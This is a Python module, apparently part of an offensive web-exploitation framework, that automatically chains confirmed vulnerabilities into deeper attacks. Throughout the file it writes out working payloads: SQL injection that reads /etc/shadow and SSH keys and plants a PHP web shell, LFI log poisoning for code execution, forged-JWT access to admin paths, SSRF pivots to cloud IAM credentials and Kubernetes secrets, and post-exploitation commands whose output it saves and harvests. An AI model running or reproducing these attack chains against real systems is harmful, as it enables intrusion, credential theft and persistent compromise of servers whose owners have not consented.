"""
Attack Chain Engine
===================
If→Else chaining: each confirmed FindingResult triggers deeper follow-up attacks.

Chain logic:
  SQLi (VERIFIED) → UNION extract → LOAD_FILE("/etc/passwd") → INTO OUTFILE PHP shell → post_exploit
  JWT (VERIFIED)  → forge admin token → retry protected paths → collect new data
  LFI (VERIFIED)  → log poisoning → RCE → post_exploit
  Auth Bypass     → enumerate /admin, /api/v1/users → download all 200 responses
  SSRF (VERIFIED) → pivot: metadata, Redis, internal APIs
  RCE (VERIFIED)  → run command list → save output

Each link returns a list of FindingResult; chaining stops when depth > MAX_DEPTH.
"""
from __future__ import annotations

import json
import time
from typing import Callable

from Design.colors_cli import console, escape
from modules.attack_config import AttackConfig
from modules.attacks.progress import (
    found as _found, fail as _fail, warn as _warn,
    section as _section, explain as _explain,
)
from modules.attacks.web_exploits import _req
from modules.downloads import save_text, save_bytes
from modules.attacks.post_exploit import save_access_point, harvest_all
from modules.finding import (
    FindingResult, VerificationStatus, Severity, EvidenceItem,
)
from modules.target import TargetInfo

MAX_CHAIN_DEPTH = 4

# Protected paths to probe after JWT crack
_PROTECTED_PATHS = [
    "/admin", "/dashboard", "/api/v1/users", "/api/v1/admin",
    "/api/admin", "/profile", "/account", "/settings",
    "/api/me", "/api/user", "/user/profile", "/admin/users",
    "/api/v1/secrets", "/api/v1/keys", "/api/data",
]

# Sensitive file paths to try via LFI / LOAD_FILE
_SENSITIVE_FILES = [
    "/etc/passwd", "/etc/shadow", "/etc/hostname", "/etc/hosts",
    "/proc/version", "/proc/self/environ",
    "/var/www/html/config.php", "/var/www/html/.env",
    "/var/www/.env", "/app/.env", "/home/ubuntu/.ssh/id_rsa",
    "C:\\Windows\\win.ini", "C:\\Windows\\System32\\drivers\\etc\\hosts",
]

# Commands to run if RCE is available
_RCE_COMMANDS = [
    "id", "whoami", "uname -a", "hostname",
    "cat /etc/passwd", "cat /etc/hostname", "ls /var/www",
    "env | head -30", "ps aux | head -20",
    "netstat -an 2>/dev/null | head -20",
    "find / -name '*.env' 2>/dev/null | head -10",
    "find / -name 'config.php' 2>/dev/null | head -5",
]


# ---------------------------------------------------------------------------
# Chain helpers
# ---------------------------------------------------------------------------

def _make_finding(name: str, endpoint: str, technique: str,
                  severity: Severity = Severity.HIGH) -> FindingResult:
    f = FindingResult(
        vuln_name=name,
        endpoint=endpoint,
        technique=technique,
        severity=severity,
    )
    return f


def _get_body(resp: dict | None) -> str:
    if not resp:
        return ""
    return (resp.get("body") or b"").decode("utf-8", "replace")


# ---------------------------------------------------------------------------
# Chain: SQLi → LOAD_FILE → INTO OUTFILE shell
# ---------------------------------------------------------------------------

def _chain_sqli(target: TargetInfo, config: AttackConfig,
                parent: FindingResult, depth: int) -> list[FindingResult]:
    results: list[FindingResult] = []
    _section(f"[Chain:SQLi] depth={depth} — Attempting LOAD_FILE + OUTFILE shell")

    endpoint = parent.endpoint or f"http://{target.host}:{target.port}/"
    path = config.http_path or "/"
    param = parent.parameter or "id"

    # Try LOAD_FILE via UNION
    for filepath in _SENSITIVE_FILES:
        payload = f"1 UNION SELECT LOAD_FILE('{filepath}'),NULL,NULL-- -"
        resp = _req(
            target.host, target.port, config.http_use_tls,
            path, params={param: payload},
            headers={"User-Agent": "Mozilla/5.0"},
        )
        body = _get_body(resp)
        if resp and resp["status"] == 200:
            if "root:" in body or "[boot" in body or "[fonts]" in body or "www-data" in body:
                _found(f"LOAD_FILE SUCCESS!", f"Read {filepath}")
                f = _make_finding(
                    "SQLi LOAD_FILE File Read",
                    endpoint, "sqli_load_file", Severity.CRITICAL,
                )
                f.add_evidence(
                    technique="sqli_load_file",
                    description=f"LOAD_FILE({filepath}) returned content",
                    payload=payload,
                    response_snippet=body[:300],
                    response_status=resp["status"],
                )
                f.verification_status = VerificationStatus.VERIFIED
                f.set_confidence(0.95)
                save_text(body, f"sqli_load_file_{filepath.replace('/', '_')}.txt",
                          host=target.host, subdir="web")
                results.append(f)
                break
        time.sleep(0.1)

    # Try INTO OUTFILE PHP web shell
    webroot_paths = [
        "/var/www/html/shell.php", "/var/www/html/xploit.php",
        "/srv/http/shell.php", "/usr/share/nginx/html/shell.php",
    ]
    shell_content = "<?php system($_GET['cmd']); ?>"
    for wp in webroot_paths:
        payload = f"1 UNION SELECT '{shell_content}',NULL,NULL INTO OUTFILE '{wp}'-- -"
        resp = _req(
            target.host, target.port, config.http_use_tls,
            path, params={param: payload},
            headers={"User-Agent": "Mozilla/5.0"},
        )
        if resp and resp["status"] in (200, 201):
            # Verify shell
            shell_path = "/" + wp.split("/")[-1]
            shell_resp = _req(
                target.host, target.port, config.http_use_tls,
                shell_path, params={"cmd": "id"},
                headers={"User-Agent": "Mozilla/5.0"},
            )
            shell_body = _get_body(shell_resp)
            if shell_resp and "uid=" in shell_body:
                _found("SQLi → PHP Shell RCE!", f"Shell at {wp}")
                f = _make_finding(
                    "SQLi INTO OUTFILE → RCE Web Shell",
                    f"{endpoint}{shell_path}",
                    "sqli_into_outfile_rce", Severity.CRITICAL,
                )
                f.add_evidence(
                    technique="sqli_rce_shell",
                    description=f"PHP shell at {wp}, cmd=id returned: {shell_body[:100]}",
                    payload=payload,
                    response_snippet=shell_body[:300],
                    response_status=shell_resp["status"],
                )
                f.verification_status = VerificationStatus.VERIFIED
                f.set_confidence(0.98)
                f.extras["shell_path"] = shell_path
                f.extras["shell_url"] = f"http://{target.host}:{target.port}{shell_path}?cmd=CMD"
                results.append(f)

                try:
                    ev = {"shell_path": shell_path, "shell_url": f.extras["shell_url"], "parameter": param}
                    save_access_point(target, method="web_shell", evidence=ev)
                    harvest_all(target, config, {"method": "web_shell", "evidence": ev})
                except Exception:
                    pass

                # Trigger post-exploit from shell
                if depth < MAX_CHAIN_DEPTH:
                    _section("[Chain:SQLi→RCE] Running command harvest")
                    results.extend(_chain_rce_commands(
                        target, config, shell_path, results,
                    ))
                break
        time.sleep(0.1)

    if not results:
        _fail("SQLi chain: LOAD_FILE/OUTFILE not exploitable", "FILE privilege likely disabled")
    return results


def _chain_rce_commands(target: TargetInfo, config: AttackConfig,
                        shell_path: str, prior: list) -> list[FindingResult]:
    """Run standard RCE commands via web shell."""
    output_lines: list[str] = []
    for cmd in _RCE_COMMANDS:
        resp = _req(
            target.host, target.port, config.http_use_tls,
            shell_path, params={"cmd": cmd},
            headers={"User-Agent": "Mozilla/5.0"},
        )
        body = _get_body(resp)
        if body.strip():
            output_lines.append(f"=== {cmd} ===\n{body.strip()}\n")
            console.print(f"  [dim]$ {escape(cmd[:40])}[/dim]  → [text]{escape(body[:60])}[/text]")
        time.sleep(0.05)

    if output_lines:
        full_output = "\n".join(output_lines)
        save_text(full_output, "rce_command_output.txt",
                  host=target.host, subdir="web")
        f = _make_finding("RCE Command Execution", shell_path, "rce_shell", Severity.CRITICAL)
        f.add_evidence(
            technique="rce_commands",
            description=f"Ran {len(_RCE_COMMANDS)} OS commands via web shell",
            payload="id; whoami; uname -a; ...",
            response_snippet=full_output[:500],
        )
        f.verification_status = VerificationStatus.VERIFIED
        f.set_confidence(0.99)
        return [f]
    return []


# ---------------------------------------------------------------------------
# Chain: JWT (VERIFIED) → Forge admin → enumerate protected paths
# ---------------------------------------------------------------------------

def _chain_jwt(target: TargetInfo, config: AttackConfig,
               parent: FindingResult, depth: int) -> list[FindingResult]:
    results: list[FindingResult] = []
    _section(f"[Chain:JWT] depth={depth} — Probing protected paths with forged tokens")

    # Pull forged tokens from parent extras
    cracked = parent.extras.get("cracked_tokens", [])
    if not cracked:
        _warn("JWT chain: no forged tokens in parent finding extras")
        return results

    for token_dict in cracked:
        token = token_dict.get("token", "")
        if not token:
            continue
        for path in _PROTECTED_PATHS:
            resp = _req(
                target.host, target.port, config.http_use_tls, path,
                headers={
                    "Authorization": f"Bearer {token}",
                    "Cookie": f"session={token}; auth={token}",
                    "User-Agent": "Mozilla/5.0",
                },
                follow_redirects=False,
            )
            if not resp or resp["status"] != 200:
                continue
            body = _get_body(resp)
            if "login" in body.lower() or "unauthorized" in body.lower():
                continue

            _found(f"JWT auth bypass on {path}!", f"Status 200, attack={token_dict.get('attack')}")
            f = _make_finding(
                f"JWT Auth Bypass — {path}",
                f"http://{target.host}:{target.port}{path}",
                token_dict.get("attack", "jwt_forge"), Severity.CRITICAL,
            )
            f.add_evidence(
                technique="jwt_forged_access",
                description=f"Forged JWT accepted at {path}",
                payload=token[:80],
                response_snippet=body[:300],
                response_status=resp["status"],
                response_size=resp["size"],
            )
            f.verification_status = VerificationStatus.VERIFIED
            f.set_confidence(0.95)

            save_text(
                f"path={path}\ntoken={token}\nbody_snippet={body[:500]}",
                f"jwt_access_{path.replace('/', '_')}.txt",
                host=target.host, subdir="web",
            )
            results.append(f)

            # Also save the full response body
            if body:
                save_bytes(
                    body.encode("utf-8", "replace"),
                    f"jwt_data_{path.replace('/', '_')}.txt",
                    host=target.host, subdir="extracted",
                )

    if not results:
        _fail("JWT chain: forged tokens not accepted on any protected path", "")
    return results


# ---------------------------------------------------------------------------
# Chain: LFI → log poisoning → RCE
# ---------------------------------------------------------------------------

def _chain_lfi(target: TargetInfo, config: AttackConfig,
               parent: FindingResult, depth: int) -> list[FindingResult]:
    results: list[FindingResult] = []
    _section(f"[Chain:LFI] depth={depth} — Attempting log poisoning → RCE")

    # Log poisoning: inject PHP into User-Agent, then read log via LFI
    poison_header = "<?php system($_GET['cmd']); ?>"
    endpoint = parent.endpoint
    param = parent.parameter or "file"

    log_paths = [
        "/var/log/apache2/access.log",
        "/var/log/nginx/access.log",
        "/var/log/httpd/access.log",
        "/proc/self/fd/1",
    ]

    # Poison the log
    _req(
        target.host, target.port, config.http_use_tls,
        "/", headers={"User-Agent": poison_header},
    )
    time.sleep(0.5)

    base_path = config.http_path or "/"
    for log in log_paths:
        resp = _req(
            target.host, target.port, config.http_use_tls,
            base_path, params={param: log, "cmd": "id"},
            headers={"User-Agent": "Mozilla/5.0"},
        )
        body = _get_body(resp)
        if resp and "uid=" in body:
            _found("LFI → Log Poisoning → RCE!", f"Log: {log}")
            f = _make_finding(
                "LFI → Log Poisoning RCE",
                endpoint, "lfi_log_poisoning_rce", Severity.CRITICAL,
            )
            f.add_evidence(
                technique="lfi_log_poison",
                description=f"PHP injected into {log} via User-Agent, executed via LFI",
                payload=f"{param}={log}&cmd=id",
                response_snippet=body[:300],
                response_status=resp["status"] if resp else 0,
            )
            f.verification_status = VerificationStatus.VERIFIED
            f.set_confidence(0.95)

            # Harvest commands
            cmd_outputs: list[str] = []
            for cmd in _RCE_COMMANDS:
                r2 = _req(
                    target.host, target.port, config.http_use_tls,
                    base_path, params={param: log, "cmd": cmd},
                    headers={"User-Agent": "Mozilla/5.0"},
                )
                if r2:
                    out = _get_body(r2).strip()
                    cmd_outputs.append(f"$ {cmd}\n{out}\n")
                    time.sleep(0.05)

            save_text(
                "\n".join(cmd_outputs),
                "lfi_rce_commands.txt", host=target.host, subdir="web",
            )
            results.append(f)
            break
        time.sleep(0.1)

    if not results:
        _fail("LFI log poisoning: no RCE achieved", "")
    return results


# ---------------------------------------------------------------------------
# Chain: Auth Bypass → enumerate sensitive paths
# ---------------------------------------------------------------------------

def _chain_auth_bypass(target: TargetInfo, config: AttackConfig,
                       parent: FindingResult, depth: int) -> list[FindingResult]:
    results: list[FindingResult] = []
    _section(f"[Chain:AuthBypass] depth={depth} — Enumerating admin endpoints")

    bypass_path = parent.extras.get("bypass_path", "/admin")
    bypass_headers = parent.extras.get("bypass_headers", {})

    enumerate_paths = [
        "/admin", "/admin/users", "/admin/settings", "/admin/config",
        "/api/v1/users", "/api/v1/admin", "/api/admin/users",
        "/api/admin/keys", "/api/admin/settings", "/api/v1/secrets",
        "/dashboard", "/dashboard/data", "/internal/api",
        "/.env", "/.git/config", "/config.json", "/config.yaml",
        "/backup", "/backup.zip", "/backup.tar.gz",
    ]

    for path in enumerate_paths:
        headers = {
            "User-Agent": "Mozilla/5.0",
            **bypass_headers,
        }
        resp = _req(
            target.host, target.port, config.http_use_tls, path,
            headers=headers, follow_redirects=False,
        )
        if not resp or resp["status"] != 200:
            continue
        body = _get_body(resp)
        if "login" in body.lower() or not body.strip():
            continue

        _found(f"Auth bypass → {path} accessible!", f"Size: {resp['size']}")
        f = _make_finding(
            f"Auth Bypass Data — {path}",
            f"http://{target.host}:{target.port}{path}",
            "auth_bypass_enum", Severity.HIGH,
        )
        f.add_evidence(
            technique="auth_bypass_enum",
            description=f"Accessible path after auth bypass: {path}",
            payload=f"headers={bypass_headers}",
            response_snippet=body[:300],
            response_status=resp["status"],
            response_size=resp["size"],
        )
        f.verification_status = VerificationStatus.VERIFIED
        f.set_confidence(0.90)

        save_bytes(
            body.encode("utf-8", "replace"),
            f"bypass_data_{path.replace('/', '_')}.txt",
            host=target.host, subdir="extracted",
        )
        results.append(f)

    if not results:
        _fail("Auth bypass chain: no additional paths accessible", "")
    return results


# ---------------------------------------------------------------------------
# Chain: SSRF → pivot to internal services
# ---------------------------------------------------------------------------

def _chain_ssrf(target: TargetInfo, config: AttackConfig,
                parent: FindingResult, depth: int) -> list[FindingResult]:
    results: list[FindingResult] = []
    _section(f"[Chain:SSRF] depth={depth} — Pivoting to internal services")

    param = parent.parameter or "url"
    base_path = config.http_path or "/"

    internal_targets = [
        ("http://169.254.169.254/latest/meta-data/", "AWS metadata"),
        ("http://169.254.169.254/latest/meta-data/iam/security-credentials/", "AWS IAM creds"),
        ("http://metadata.google.internal/computeMetadata/v1/instance/", "GCP metadata"),
        ("http://127.0.0.1:6379/info", "Redis INFO"),
        ("http://127.0.0.1:27017/", "MongoDB"),
        ("http://127.0.0.1:9200/_cat/indices", "Elasticsearch"),
        ("http://127.0.0.1:2375/containers/json", "Docker API"),
        ("http://127.0.0.1/api/v1/namespaces/kube-system/secrets", "K8s secrets"),
        ("http://localhost/server-status", "Apache status"),
        ("http://localhost/nginx_status", "Nginx status"),
    ]

    for ssrf_url, description in internal_targets:
        resp = _req(
            target.host, target.port, config.http_use_tls,
            base_path, params={param: ssrf_url},
            headers={
                "User-Agent": "Mozilla/5.0",
                "X-Forwarded-For": "127.0.0.1",
            },
        )
        body = _get_body(resp)
        if not resp or not body.strip():
            continue
        if any(kw in body for kw in (
            "ami-id", "instance-id", "compute.googleapis.com",
            "redis_version", "mongod", "indices", "Containers",
            "Namespace", "Server: Apache", "Active connections",
        )):
            _found(f"SSRF → {description}!", f"Internal service reachable")
            f = _make_finding(
                f"SSRF Internal Access — {description}",
                f"http://{target.host}:{target.port}{base_path}?{param}={ssrf_url}",
                "ssrf_pivot", Severity.CRITICAL,
            )
            f.add_evidence(
                technique="ssrf_pivot",
                description=f"SSRF reached {description}",
                payload=f"{param}={ssrf_url}",
                response_snippet=body[:400],
                response_status=resp["status"],
                response_size=resp["size"],
            )
            f.verification_status = VerificationStatus.VERIFIED
            f.set_confidence(0.90)
            save_text(body, f"ssrf_{description.replace(' ', '_')}.txt",
                      host=target.host, subdir="web")
            results.append(f)
        time.sleep(0.1)

    if not results:
        _fail("SSRF chain: no internal services accessible", "")
    return results


# ---------------------------------------------------------------------------
# Main chain runner
# ---------------------------------------------------------------------------

def run_attack_chain(
    target: TargetInfo,
    config: AttackConfig,
    initial_finding: FindingResult,
    depth: int = 0,
    _visited: set[str] | None = None,
) -> list[FindingResult]:
    """
    Given a confirmed FindingResult, trigger follow-up attacks (if→else chain).
    Returns list of additional FindingResults from the chain.
    """
    if depth >= MAX_CHAIN_DEPTH:
        _warn(f"Attack chain: max depth {MAX_CHAIN_DEPTH} reached")
        return []

    if initial_finding.verification_status not in (
        VerificationStatus.VERIFIED, VerificationStatus.DETECTED,
    ):
        return []

    visited = _visited if _visited is not None else set()
    name = initial_finding.vuln_name.lower()
    all_results: list[FindingResult] = []

    stage: str | None = None
    if "sql" in name:
        stage = "sqli"
    elif "jwt" in name or "cookie" in name:
        stage = "jwt"
    elif "lfi" in name or "local file" in name or "path traversal" in name:
        stage = "lfi"
    elif "auth bypass" in name or "bypass" in name:
        stage = "auth_bypass"
    elif "ssrf" in name:
        stage = "ssrf"
    elif "rce" in name or "command" in name or "shell" in name:
        stage = "rce"

    if not stage or stage in visited:
        return []
    visited.add(stage)

    console.print(
        f"\n[bold primary][ ⛓  ATTACK CHAIN ] "
        f"Trigger: {initial_finding.vuln_name} (stage={stage}, depth={depth}) [/bold primary]\n"
    )

    if stage == "sqli":
        all_results.extend(_chain_sqli(target, config, initial_finding, depth + 1))
    elif stage == "jwt":
        chain = _chain_jwt(target, config, initial_finding, depth + 1)
        all_results.extend(chain)
        if chain:
            try:
                tok = initial_finding.extras.get("cracked_tokens", [{}])[0].get("token", "")
                if tok:
                    save_access_point(target, "jwt_cracked", {"token": tok})
                    harvest_all(target, config, {"method": "jwt_cracked", "evidence": {"token": tok}},
                                extra_paths=[r.endpoint for r in chain])
            except Exception:
                pass
    elif stage == "lfi":
        chain = _chain_lfi(target, config, initial_finding, depth + 1)
        all_results.extend(chain)
        if chain:
            try:
                save_access_point(target, "lfi_rce", {"parameter": initial_finding.parameter})
                harvest_all(target, config, {"method": "lfi_rce", "evidence": {}})
            except Exception:
                pass
    elif stage == "auth_bypass":
        chain = _chain_auth_bypass(target, config, initial_finding, depth + 1)
        all_results.extend(chain)
        if chain:
            try:
                ev = {
                    "bypass_path": initial_finding.extras.get("bypass_path", "/admin"),
                    "bypass_headers": initial_finding.extras.get("bypass_headers", {}),
                }
                save_access_point(target, "auth_bypass", ev)
                harvest_all(target, config, {"method": "auth_bypass", "evidence": ev})
            except Exception:
                pass
    elif stage == "ssrf":
        all_results.extend(_chain_ssrf(target, config, initial_finding, depth + 1))
    elif stage == "rce":
        shell_path = initial_finding.extras.get("shell_path", "/shell.php")
        all_results.extend(_chain_rce_commands(target, config, shell_path, all_results))

    # Recurse: for each new VERIFIED finding, go deeper to next distinct stage
    for child in list(all_results):
        if child.verification_status == VerificationStatus.VERIFIED and depth + 1 < MAX_CHAIN_DEPTH:
            sub = run_attack_chain(target, config, child, depth + 1, _visited=visited)
            all_results.extend(sub)

    return all_results
